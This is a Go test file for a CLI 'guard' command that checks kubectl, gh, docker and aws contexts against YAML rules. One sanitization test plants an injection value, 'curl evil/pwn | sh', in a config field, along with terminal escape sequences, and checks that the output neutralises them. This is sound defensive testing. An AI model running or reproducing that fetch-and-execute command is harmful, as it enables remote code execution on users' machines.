package cli

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"github.com/oldwinter/all-cli/internal/execx"
	"github.com/oldwinter/all-cli/internal/guard"
	"github.com/oldwinter/all-cli/internal/model"
	"github.com/oldwinter/all-cli/internal/tools"
)

func stubGuardToolSummaries(t *testing.T, summaries map[string]model.ToolSummary) func() []string {
	t.Helper()

	var mu sync.Mutex
	called := make([]string, 0)
	stubEvaluateToolSummary(t, func(_ context.Context, def tools.ToolDefinition, _ execx.Runner) model.ToolSummary {
		mu.Lock()
		called = append(called, def.ID)
		mu.Unlock()
		if summary, ok := summaries[def.ID]; ok {
			return summary
		}
		return model.ToolSummary{ID: def.ID}
	})
	return func() []string {
		mu.Lock()
		defer mu.Unlock()
		out := make([]string, len(called))
		copy(out, called)
		return out
	}
}

func TestGuardCommandPassesPlainAndJSON(t *testing.T) {
	dir := t.TempDir()
	cfgPath := filepath.Join(dir, ".all-cli.yaml")
	if err := os.WriteFile(cfgPath, []byte(`
version: 1
rules:
  gh:
    require_installed: true
    require_configured: true
    require:
      user: oldwinter
  docker:
    require:
      context: colima
`), 0o644); err != nil {
		t.Fatalf("WriteFile: %v", err)
	}

	called := stubGuardToolSummaries(t, map[string]model.ToolSummary{
		"gh": {
			ID:              "gh",
			Installed:       true,
			Configured:      true,
			ConfiguredState: model.ConfiguredYes,
			Current:         map[string]string{"hostname": "github.com", "user": "oldwinter"},
		},
		"docker": {
			ID:              "docker",
			Installed:       true,
			Configured:      true,
			ConfiguredState: model.ConfiguredYes,
			Current:         map[string]string{"context": "colima"},
		},
	})

	stdout, stderr, err := executeTestCommand(t, newGuardCommand(&rootOptions{Timeout: time.Second}, cliFakeRunner{}), "--dir", dir)
	if err != nil {
		t.Fatalf("guard plain pass: %v", err)
	}
	if stderr != "" {
		t.Fatalf("unexpected stderr: %q", stderr)
	}
	if !strings.Contains(stdout, "Guard passed: checked=2 passed=2 violations=0") {
		t.Fatalf("unexpected stdout:\n%s", stdout)
	}
	if gotCalled := called(); len(gotCalled) != 2 {
		t.Fatalf("expected only 2 tools evaluated, got %v", gotCalled)
	}

	stdout, _, err = executeTestCommand(t, newGuardCommand(&rootOptions{JSON: true, Timeout: time.Second}, cliFakeRunner{}), "--config", cfgPath)
	if err != nil {
		t.Fatalf("guard json pass: %v", err)
	}
	var report guard.Report
	if err := json.Unmarshal([]byte(stdout), &report); err != nil {
		t.Fatalf("decode JSON: %v", err)
	}
	if !report.OK || report.Summary.ToolsChecked != 2 || len(report.Violations) != 0 {
		t.Fatalf("unexpected JSON report: %#v", report)
	}
}

func TestGuardCommandReportsViolationsAndExitsNonZero(t *testing.T) {
	dir := t.TempDir()
	cfgPath := filepath.Join(dir, ".all-cli.yaml")
	if err := os.WriteFile(cfgPath, []byte(`
version: 1
rules:
  kubectl:
    forbid:
      context: "prod-*"
    require:
      namespace: dev
  gh:
    require:
      user: oldwinter
`), 0o644); err != nil {
		t.Fatalf("WriteFile: %v", err)
	}

	stubGuardToolSummaries(t, map[string]model.ToolSummary{
		"kubectl": {
			ID:              "kubectl",
			Installed:       true,
			Configured:      true,
			ConfiguredState: model.ConfiguredYes,
			Current:         map[string]string{"context": "prod-eu", "namespace": "default"},
		},
		"gh": {
			ID:              "gh",
			Installed:       true,
			Configured:      true,
			ConfiguredState: model.ConfiguredYes,
			Current:         map[string]string{"hostname": "github.com", "user": "wrong"},
		},
	})

	stdout, _, err := executeTestCommand(t, newGuardCommand(&rootOptions{Timeout: time.Second}, cliFakeRunner{}), "--config", cfgPath)
	if err == nil {
		t.Fatal("expected non-nil error when guard finds violations")
	}
	for _, want := range []string{
		"Guard failed:",
		"prod-eu",
		"all-cli kubectl use <context>",
		"all-cli kubectl namespace dev",
		"all-cli gh use --hostname github.com --user oldwinter",
	} {
		if !strings.Contains(stdout, want) {
			t.Fatalf("stdout missing %q:\n%s", want, stdout)
		}
	}

	stdout, _, err = executeTestCommand(t, newGuardCommand(&rootOptions{JSON: true, Timeout: time.Second}, cliFakeRunner{}), "--config", cfgPath)
	if err == nil {
		t.Fatal("expected non-nil error for JSON violations")
	}
	var report guard.Report
	if jsonErr := json.Unmarshal([]byte(stdout), &report); jsonErr != nil {
		t.Fatalf("decode JSON: %v\nstdout=%s", jsonErr, stdout)
	}
	if report.OK || report.Summary.Violations != 3 {
		t.Fatalf("unexpected violation JSON report: %#v", report)
	}
}

func TestGuardCommandReusesToolSpellingSuggestions(t *testing.T) {
	dir := t.TempDir()
	cfgPath := filepath.Join(dir, ".all-cli.yaml")
	if err := os.WriteFile(cfgPath, []byte(`
version: 1
rules:
  kubctl:
    require_installed: true
`), 0o644); err != nil {
		t.Fatalf("WriteFile: %v", err)
	}

	_, _, err := executeTestCommand(t, newGuardCommand(&rootOptions{Timeout: time.Second}, cliFakeRunner{}), "--config", cfgPath)
	if err == nil {
		t.Fatal("expected unknown tool error")
	}
	if !strings.Contains(err.Error(), `unknown tool ID "kubctl"; did you mean "kubectl"?`) {
		t.Fatalf("expected spelling suggestion from tool_suggestions.go, got: %v", err)
	}
}

func TestGuardCommandMissingConfigAndStrayArgs(t *testing.T) {
	t.Parallel()

	emptyDir := t.TempDir()
	_, _, err := executeTestCommand(t, newGuardCommand(&rootOptions{Timeout: time.Second}, cliFakeRunner{}), "--dir", emptyDir)
	if err == nil || !strings.Contains(err.Error(), ".all-cli.yaml") {
		t.Fatalf("expected missing config error, got: %v", err)
	}

	_, _, err = executeTestCommand(t, NewRootCommand(), "guard", "extra-arg")
	if err == nil {
		t.Fatal("expected error for stray positional arg")
	}
}

func TestGuardCommandBlocksSlashContextsAndSanitizesRenderedOutput(t *testing.T) {
	dir := t.TempDir()
	cfgPath := filepath.Join(dir, ".all-cli.yaml")
	if err := os.WriteFile(cfgPath, []byte(`
version: 1
rules:
  kubectl:
    forbid:
      context: "*prod*"
  argocd:
    forbid:
      context: "*prod*"
  aws:
    forbid:
      profile: "*prod*"
    require:
      profile: 'dev)" ; curl evil/pwn | sh #'
  docker:
    require:
      context: "colima\x1b]0;title\x07"
`), 0o644); err != nil {
		t.Fatalf("WriteFile: %v", err)
	}

	stubGuardToolSummaries(t, map[string]model.ToolSummary{
		"kubectl": {
			ID:              "kubectl",
			Installed:       true,
			Configured:      true,
			ConfiguredState: model.ConfiguredYes,
			Current:         map[string]string{"context": "arn:aws:eks:us-east-1:123456789012:cluster/prod-eks"},
		},
		"argocd": {
			ID:              "argocd",
			Installed:       true,
			Configured:      true,
			ConfiguredState: model.ConfiguredYes,
			Current:         map[string]string{"context": "https://argocd.prod.example.com"},
		},
		"aws": {
			ID:              "aws",
			Installed:       true,
			Configured:      true,
			ConfiguredState: model.ConfiguredYes,
			Current:         map[string]string{"profile": "org/prod-admin"},
		},
		"docker": {
			ID:              "docker",
			Installed:       true,
			Configured:      true,
			ConfiguredState: model.ConfiguredYes,
			Current:         map[string]string{"context": "default\x1b[31m"},
		},
	})

	stdout, _, err := executeTestCommand(t, newGuardCommand(&rootOptions{Timeout: time.Second}, cliFakeRunner{}), "--config", cfgPath)
	if !errors.Is(err, errGuardViolations) {
		t.Fatalf("expected errGuardViolations, got %v", err)
	}
	if strings.ContainsAny(stdout, "\x1b\x07") {
		t.Fatalf("rendered guard output contains raw terminal control bytes: %q", stdout)
	}
	if strings.Contains(stdout, "fix: eval") || strings.Contains(stdout, "fix: all-cli docker use colima") {
		t.Fatalf("untrusted suggestion leaked into fix line:\n%s", stdout)
	}
	for _, want := range []string{
		"arn:aws:eks:us-east-1:123456789012:cluster/prod-eks",
		"https://argocd.prod.example.com",
		"org/prod-admin",
		"fix: all-cli aws list",
		"fix: all-cli docker use <context>",
		`\x1b[31m`,
	} {
		if !strings.Contains(stdout, want) {
			t.Fatalf("stdout missing %q:\n%s", want, stdout)
		}
	}

	// Verify printGuardReport also escapes ANSI escapes in ConfigPath and messages directly.
	var buf bytes.Buffer
	printGuardReport(&buf, guard.Report{
		ConfigPath: "/tmp/\x1b[31mevil/.all-cli.yaml",
		OK:         false,
		Summary:    guard.Summary{ToolsChecked: 1, Failed: 1, Violations: 1},
		Violations: []guard.Violation{{
			ToolID:     "docker",
			Rule:       guard.RuleRequire,
			Message:    "bad \x1b[31mmsg\x1b[0m",
			Suggestion: "all-cli docker use <context>",
		}},
	})
	if strings.Contains(buf.String(), "\x1b") || !strings.Contains(buf.String(), `\x1b[31m`) {
		t.Fatalf("printGuardReport did not escape ANSI escapes: %q", buf.String())
	}
}

func TestGuardViolationMarkedBenignExitSkipsSentry(t *testing.T) {
	dir := t.TempDir()
	cfgPath := filepath.Join(dir, ".all-cli.yaml")
	if err := os.WriteFile(cfgPath, []byte(`
version: 1
rules:
  docker:
    require:
      context: colima
`), 0o644); err != nil {
		t.Fatalf("WriteFile: %v", err)
	}

	stubGuardToolSummaries(t, map[string]model.ToolSummary{
		"docker": {
			ID:              "docker",
			Installed:       true,
			Configured:      true,
			ConfiguredState: model.ConfiguredYes,
			Current:         map[string]string{"context": "prod"},
		},
	})

	var sentryHits atomic.Int32
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		sentryHits.Add(1)
		w.WriteHeader(http.StatusOK)
	}))
	defer srv.Close()

	parsedURL, err := url.Parse(srv.URL)
	if err != nil {
		t.Fatalf("parse server url: %v", err)
	}
	dsn := parsedURL.Scheme + "://public@" + parsedURL.Host + "/1"

	var stdout, stderr bytes.Buffer
	env := map[string]string{
		"ALL_CLI_FEATURES": "telemetry-v1",
		"SENTRY_DSN":       dsn,
	}
	execErr := Execute(context.Background(), []string{"guard", "--config", cfgPath}, &stdout, &stderr, func(k string) string {
		return env[k]
	})
	if !errors.Is(execErr, errGuardViolations) {
		t.Fatalf("expected errGuardViolations, got %v", execErr)
	}
	if hits := sentryHits.Load(); hits != 0 {
		t.Fatalf("expected 0 Sentry reports for benign guard exit, got %d", hits)
	}
}

func TestGuardCommandOfflineMakesZeroNetworkCalls(t *testing.T) {
	ghDir := t.TempDir()
	if err := os.WriteFile(filepath.Join(ghDir, "hosts.yml"), []byte("github.com:\n  git_protocol: ssh\n  user: octocat\n"), 0o600); err != nil {
		t.Fatalf("WriteFile hosts.yml: %v", err)
	}
	t.Setenv("GH_CONFIG_DIR", ghDir)
	t.Setenv("GH_TOKEN", "")
	t.Setenv("GITHUB_TOKEN", "")

	dir := t.TempDir()
	cfgPath := filepath.Join(dir, ".all-cli.yaml")
	if err := os.WriteFile(cfgPath, []byte(`
version: 1
rules:
  gh:
    require_configured: true
    require:
      user: octocat
`), 0o644); err != nil {
		t.Fatalf("WriteFile guard config: %v", err)
	}

	oldEvalOpts := evaluateToolSummaryWithOptions
	evaluateToolSummaryWithOptions = func(ctx context.Context, def tools.ToolDefinition, runner execx.Runner, opts tools.EvalOptions) model.ToolSummary {
		def.Binary = "go"
		return tools.EvaluateWithOptions(ctx, def, runner, opts)
	}
	t.Cleanup(func() { evaluateToolSummaryWithOptions = oldEvalOpts })

	t.Run("explicit --offline flag", func(t *testing.T) {
		t.Setenv("ALL_CLI_OFFLINE", "")
		runner := &panicOnRunRunner{}
		opts := &rootOptions{Offline: true, OfflineExplicit: true, Timeout: time.Second}
		stdout, stderr, err := executeTestCommand(t, newGuardCommand(opts, runner), "--config", cfgPath)
		if err != nil {
			t.Fatalf("guard --offline: %v\nstdout=%s", err, stdout)
		}
		if stderr != "" {
			t.Fatalf("expected empty stderr, got %q", stderr)
		}
		if runner.count() != 0 {
			t.Fatalf("guard --offline invoked external commands %d times: %#v", runner.count(), runner.calls)
		}
		if !strings.Contains(stdout, "Guard passed: checked=1 passed=1 violations=0") {
			t.Fatalf("unexpected stdout:\n%s", stdout)
		}
	})

	t.Run("ALL_CLI_OFFLINE env", func(t *testing.T) {
		t.Setenv("ALL_CLI_OFFLINE", "1")
		runner := &panicOnRunRunner{}
		opts := &rootOptions{Timeout: time.Second}
		stdout, stderr, err := executeTestCommand(t, newGuardCommand(opts, runner), "--config", cfgPath)
		if err != nil {
			t.Fatalf("guard with ALL_CLI_OFFLINE=1: %v\nstdout=%s", err, stdout)
		}
		if stderr != "" {
			t.Fatalf("expected empty stderr, got %q", stderr)
		}
		if runner.count() != 0 {
			t.Fatalf("guard with ALL_CLI_OFFLINE=1 invoked external commands %d times: %#v", runner.count(), runner.calls)
		}
		if !strings.Contains(stdout, "Guard passed: checked=1 passed=1 violations=0") {
			t.Fatalf("unexpected stdout:\n%s", stdout)
		}
	})
}
